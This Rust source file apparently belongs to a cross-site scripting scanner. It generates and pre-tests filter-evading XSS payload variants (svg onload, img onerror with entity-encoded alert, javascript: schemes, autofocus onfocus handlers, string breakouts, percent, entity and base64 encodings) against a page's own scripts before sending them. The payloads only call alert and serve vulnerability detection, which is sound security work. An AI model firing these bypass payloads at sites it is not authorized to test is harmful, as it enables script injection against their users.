//! Payloads that are tried on the page at hand before one is sent.
//!
//! A script may change a value on its way: `q.replace('<', '')`, `q.toUpperCase()`,
//! `if (u.includes('example.com'))`. What it makes of a payload is told without a request:
//! the page of the harmless value is run with the payload in its place. So only what would
//! run there is sent, and the answer has to show that it does.

use super::page::Kind;
use crate::parameter_analysis::{Location, Param};
use crate::scanning::markers;
use regex::Regex;
use std::ops::Range;
use std::sync::LazyLock;

/// What is read of a page to try payloads on it, in bytes. Each try reads it once more.
const MAX_READ: usize = 8 << 20;
/// The largest page of which it is told that it does nothing with a value: that takes a try
/// for every payload.
const MAX_PAGE_OF_DATA: usize = 512 << 10;
/// Payloads that are kept for one page.
const MAX_TRIALS: usize = 8;
/// Words that a script looks for, which are put into a payload.
const MAX_WORDS: usize = 3;

/// How a payload is written.
#[derive(Debug, Clone, PartialEq)]
enum Way {
    Plain,
    /// With another element, for a script that takes out some words.
    OtherTag,
    /// Without a space.
    NoSpace,
    /// Behind signs for a script that changes the first ones only.
    BehindSigns,
    /// The call has no letters, for a script that changes their case.
    NoLetters,
    /// Without a marker.
    Short,
    /// In the attribute that has the value: no `<` and no `>`.
    Handler,
    /// The address of the attribute that has the value.
    Scheme,
    /// Out of a string of the code in the attribute that has the value, with this quote.
    Call(char),
    /// The scheme in mixed case.
    MixedCase,
    /// With a word that the script looks for behind it.
    WithWord(String),
    /// The word is the host behind the scheme.
    WithHost(String),
    /// Encoded for an address, as references, or as escapes of a string. The script decodes it.
    Percent,
    References,
    Escapes,
    Base64,
}

/// A payload for the place `kind`.
#[derive(Debug, Clone, PartialEq)]
pub struct Trial {
    pub(crate) kind: Kind,
    way: Way,
}

impl Trial {
    pub(crate) fn plain(kind: Kind) -> Self {
        Self {
            kind,
            way: Way::Plain,
        }
    }

    /// What calls `alert` with `number` there.
    pub(crate) fn payload(&self, number: u32) -> String {
        let marker = markers::class_marker();
        let plain = self.kind.payload(number);
        let end = plain.find("<img").map_or("", |at| &plain[..at]);
        match &self.way {
            Way::Plain => plain,
            Way::OtherTag => format!("{end}<svg onload=alert({number}) class={marker}>"),
            Way::NoSpace => {
                let end = end.trim_start();
                format!("{end}<svg/class=\"{marker}\"/onload=alert({number})>")
            }
            Way::BehindSigns => format!("<>\"'&{plain}"),
            Way::NoLetters => {
                let call = "&#97;&#108;&#101;&#114;&#116;";
                format!("{end}<img src=x onerror={call}({number}) class={marker}>")
            }
            Way::Short => format!("{end}<svg onload=alert({number})>"),
            Way::Handler => {
                let quote = end.trim_end_matches('>');
                let open = if quote.is_empty() { "" } else { quote };
                format!(
                    "{quote} tabindex=1 autofocus onfocus=alert({number}) class={marker} x={open}"
                )
            }
            Way::Scheme => format!("javascript:alert({number})//{marker}"),
            Way::Call(quote) => format!("{quote});alert({number})//{marker}"),
            Way::MixedCase => plain.replacen("javascript", "JaVaScRiPt", 1),
            Way::WithWord(word) => format!("{plain}//{word}"),
            Way::WithHost(word) => {
                format!("javascript://{word}/%0aalert({number})//{marker}")
            }
            Way::Percent => encoded(&plain, |sign| format!("%{sign:02X}")),
            Way::References => encoded(&plain, |sign| format!("&#{sign};")),
            Way::Escapes => encoded(&plain, |sign| format!("\\u{sign:04x}")),
            Way::Base64 => {
                // Without a `=` at the end, and without what a server writes in another way.
                let forms = (0..3).map(|before| {
                    let plain = format!("{}{plain}", " ".repeat(before));
                    let behind = " ".repeat((3 - plain.len() % 3) % 3);
                    crate::encoding::base64_encode(&format!("{plain}{behind}"))
                });
                let mut forms: Vec<String> = forms.collect();
                let best = forms.iter().position(|form| !form.contains(['+', '/']));
                forms.swap_remove(best.unwrap_or(0))
            }
        }
    }

    /// [`Self::payload`] as it has to be put into `param`: a query keeps a `%XX` as it is.
    pub(crate) fn payload_for(&self, param: &Param, number: u32) -> String {
        let payload = self.payload(number);
        match self.way == Way::Percent && param.location == Location::Query {
            true => payload.replace('%', "%25"),
            false => payload,
        }
    }

    /// The signs of the payload that a server may refuse.
    pub(crate) fn signs(&self) -> String {
        let payload = self.payload(1);
        let signs = payload.chars().filter(|c| "<>\"'`&%\\".contains(*c));
        signs.collect()
    }

    /// Whether the payload shows nothing of itself before a script has decoded it.
    pub(super) fn is_hidden(&self) -> bool {
        self.way == Way::Base64
    }

    /// Whether a filter that refused `signs`, which another one has, refuses this one.
    pub(crate) fn is_refused_with(&self, signs: &str) -> bool {
        let own = self.signs();
        self.way != Way::OtherTag && signs.chars().all(|sign| own.contains(sign))
    }

    /// All ways for `kind`, the most common ones first. `words` are what the scripts look for.
    fn all(kind: Kind, words: &[String], is_decoded: bool) -> Vec<Self> {
        let mut ways = vec![Way::Plain];
        match kind {
            Kind::Markup(quote) => {
                ways.extend([
                    Way::OtherTag,
                    Way::NoSpace,
                    Way::BehindSigns,
                    Way::NoLetters,
                    Way::Short,
                ]);
                if quote.is_some() {
                    ways.extend([Way::Scheme, Way::Handler, Way::Call('\''), Way::Call('"')]);
                }
            }
            Kind::Address => {
                ways.push(Way::MixedCase);
                ways.extend(words.iter().cloned().map(Way::WithWord));
                ways.extend(words.iter().cloned().map(Way::WithHost));
            }
            Kind::Script => ways.extend(words.iter().cloned().map(Way::WithWord)),
            Kind::Code(_) => {}
        }
        ways.extend([Way::Percent, Way::References, Way::Escapes]);
        if is_decoded {
            ways.push(Way::Base64);
        }
        ways.into_iter().map(|way| Self { kind, way }).collect()
    }
}

fn encoded(text: &str, write: impl Fn(u8) -> String) -> String {
    let mut out = String::with_capacity(text.len() * 3);
    for c in text.chars() {
        match c.is_ascii_alphanumeric() || !c.is_ascii() {
            true => out.push(c),
            false => out.push_str(&write(c as u8)),
        }
    }
    out
}

/// What may run on `page`, which shows the harmless value that `marker` starts: `kinds` are
/// the places that this one gets to.
pub(super) fn trials(page: &str, marker: &str, kinds: &[Kind]) -> Vec<Trial> {
    let plain = || kinds.iter().copied().map(Trial::plain).collect();
    let words = words_of(page);
    let is_decoded = page.contains("atob(");
    // A harmless value is no address of its own.
    let is_parsed = page.contains("new URL(") || page.contains("URL.canParse(");
    let is_told = words.is_empty() && !is_decoded && !is_parsed;
    let mut left = MAX_READ / page.len().max(1);
    if kinds.is_empty() && is_told || left == 0 {
        return plain();
    }
    // A script that looks for a word stops the harmless value, as one that decodes it does.
    let guessed = [Kind::Address, Kind::Script, Kind::Markup(None)];
    let kinds = match kinds {
        [] => &guessed[..],
        kinds => kinds,
    };
    let places = places_of(page, marker);
    let has_code = places.iter().any(|(_, place)| *place == Place::Attribute);
    let mut found = Vec::new();
    for trial in kinds
        .iter()
        .flat_map(|kind| Trial::all(*kind, &words, is_decoded))
    {
        if found.len() >= MAX_TRIALS {
            break;
        }
        // One that needs the same signs says no more, but if a filter takes out words.
        let is_like = |(is_guarded, other): &(bool, Trial)| {
            let signs = trial.signs();
            !is_guarded && other.signs().chars().all(|sign| signs.contains(sign))
        };
        if trial.way != Way::OtherTag && found.iter().any(is_like) {
            continue;
        }
        let payload = trial.payload(1);
        // Many servers escape a value as HTML wherever it goes.
        let escaped = payload.replace('&', "&amp;").replace('"', "&quot;");
        let escaped = escaped.replace('\'', "&#39;");
        let escaped = escaped.replace('<', "&lt;").replace('>', "&gt;");
        let ways = [(&payload, true), (&escaped, true), (&payload, false)];
        let runs = ways.iter().find_map(|(payload, for_code)| {
            if !for_code && !has_code || left == 0 {
                return None;
            }
            left -= 1;
            let page = with_payload(page, &places, payload, *for_code);
            trial.runs(&page, 1)
        });
        if let Some(runs) = runs {
            found.push((runs.guarded, trial));
        }
    }
    found.sort_by_key(|(is_guarded, _)| *is_guarded);
    found.into_iter().map(|(_, trial)| trial).collect()
}

/// Whether the scripts of `page` do nothing with the value that `marker` starts, whatever it
/// is: an address, markup, or code, with what they look for in one.
pub(crate) fn is_data(page: &str, marker: &str) -> bool {
    let places = places_of(page, marker);
    if places.is_empty() || page.len() > MAX_PAGE_OF_DATA {
        return false;
    }
    let words = words_of(page);
    let is_decoded = page.contains("atob(");
    let kinds = [Kind::Address, Kind::Markup(None), Kind::Code(None)];
    let mut values = kinds
        .iter()
        .flat_map(|kind| Trial::all(*kind, &words, is_decoded));
    values.all(|trial| {
        let payload = trial.payload(1);
        let page = with_payload(page, &places, &payload, true);
        !trial.is_hidden() && super::do_nothing(&page, &[], &payload, markers::class_marker())
    })
}

/// The texts that the scripts of `page` look for in an address.
fn words_of(page: &str) -> Vec<String> {
    static ASKS: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(
            r#"(?x)
            \.(?:includes|indexOf|search|match|endsWith|lastIndexOf)\(\s*["']([\w.:/?=\#-]{2,60})["']
            | /\^?((?:(?:[\w-]|\\[./]|:)\??){3,60})\$?/i?\.test\("#,
        )
        .expect("a valid pattern")
    });
    let mut words: Vec<String> = Vec::new();
    for found in ASKS.captures_iter(page) {
        let word = found.get(1).or(found.get(2));
        let word = word
            .map_or("", |word| word.as_str())
            .replace(['\\', '?'], "");
        if !words.contains(&word) && words.len() < MAX_WORDS {
            words.push(word);
        }
    }
    words
}

/// What a copy of the value on a page is in.
#[derive(Clone, Copy, PartialEq)]
enum Place {
    Script,
    /// A string of the code or the JSON in an attribute.
    Attribute,
    Markup,
}

fn places_of(page: &str, marker: &str) -> Vec<(Range<usize>, Place)> {
    let lower = page.to_ascii_lowercase();
    let is_word = |c: char| c.is_ascii_alphanumeric();
    let mut places: Vec<(Range<usize>, Place)> = Vec::new();
    // The last script that was opened and not closed, and how far that is known.
    let (mut script, mut from): (Option<usize>, usize) = (None, 0);
    for (at, _) in page.match_indices(marker) {
        if places.last().is_some_and(|(last, _)| at < last.end) {
            continue;
        }
        let rest = &page[at..];
        let end = at + rest.find(|c| !is_word(c)).unwrap_or(rest.len());
        // The value may start with this one.
        let at = match page[..at].ends_with(markers::open_marker()) {
            true => at - markers::open_marker().len(),
            false => at,
        };
        let before = &lower[..at];
        let new = &before[from.min(at)..];
        match (new.rfind("<script"), new.rfind("</script")) {
            (Some(open), close) if close.is_none_or(|close| close < open) => {
                script = Some(from + open);
            }
            (_, Some(_)) => script = None,
            _ => {}
        }
        from = at;
        let is_in_script = script.is_some_and(|open| before[open..].contains('>'));
        // `onclick="go('…')"`, `data-row="{&quot;q&quot;:&quot;…"`
        let quotes = ["'", "&#39;", "&#039;", "&#x27;", "&quot;", "&#34;", ":\""];
        let is_first = before.trim_end_matches(['\'', '"']).ends_with('=');
        let is_in_string = !is_first && quotes.iter().any(|quote| before.ends_with(quote));
        let place = match (is_in_script, is_in_string) {
            (true, _) => Place::Script,
            (_, true) => Place::Attribute,
            _ => Place::Markup,
        };
        places.push((at..end, place));
    }
    places
}

/// `page` as a server writes it that escapes `payload` for each place. Without `for_code` it
/// does not know that an attribute may have code.
fn with_payload(
    page: &str,
    places: &[(Range<usize>, Place)],
    payload: &str,
    for_code: bool,
) -> String {
    // Few escape a `%`, which a `javascript:` address decodes.
    let in_script = encoded(payload, |sign| match sign {
        b'%' => "%".to_string(),
        sign => format!("\\u{sign:04x}"),
    });
    let in_markup = encoded(payload, |sign| format!("&#{sign};"));
    let mut out = String::with_capacity(page.len() + places.len() * in_script.len());
    let mut last = 0;
    for (range, place) in places {
        out.push_str(&page[last..range.start]);
        out.push_str(match place {
            Place::Script => &in_script,
            Place::Attribute if for_code => &in_script,
            _ => &in_markup,
        });
        last = range.end;
    }
    out.push_str(&page[last..]);
    out
}

#[cfg(test)]
mod tests;
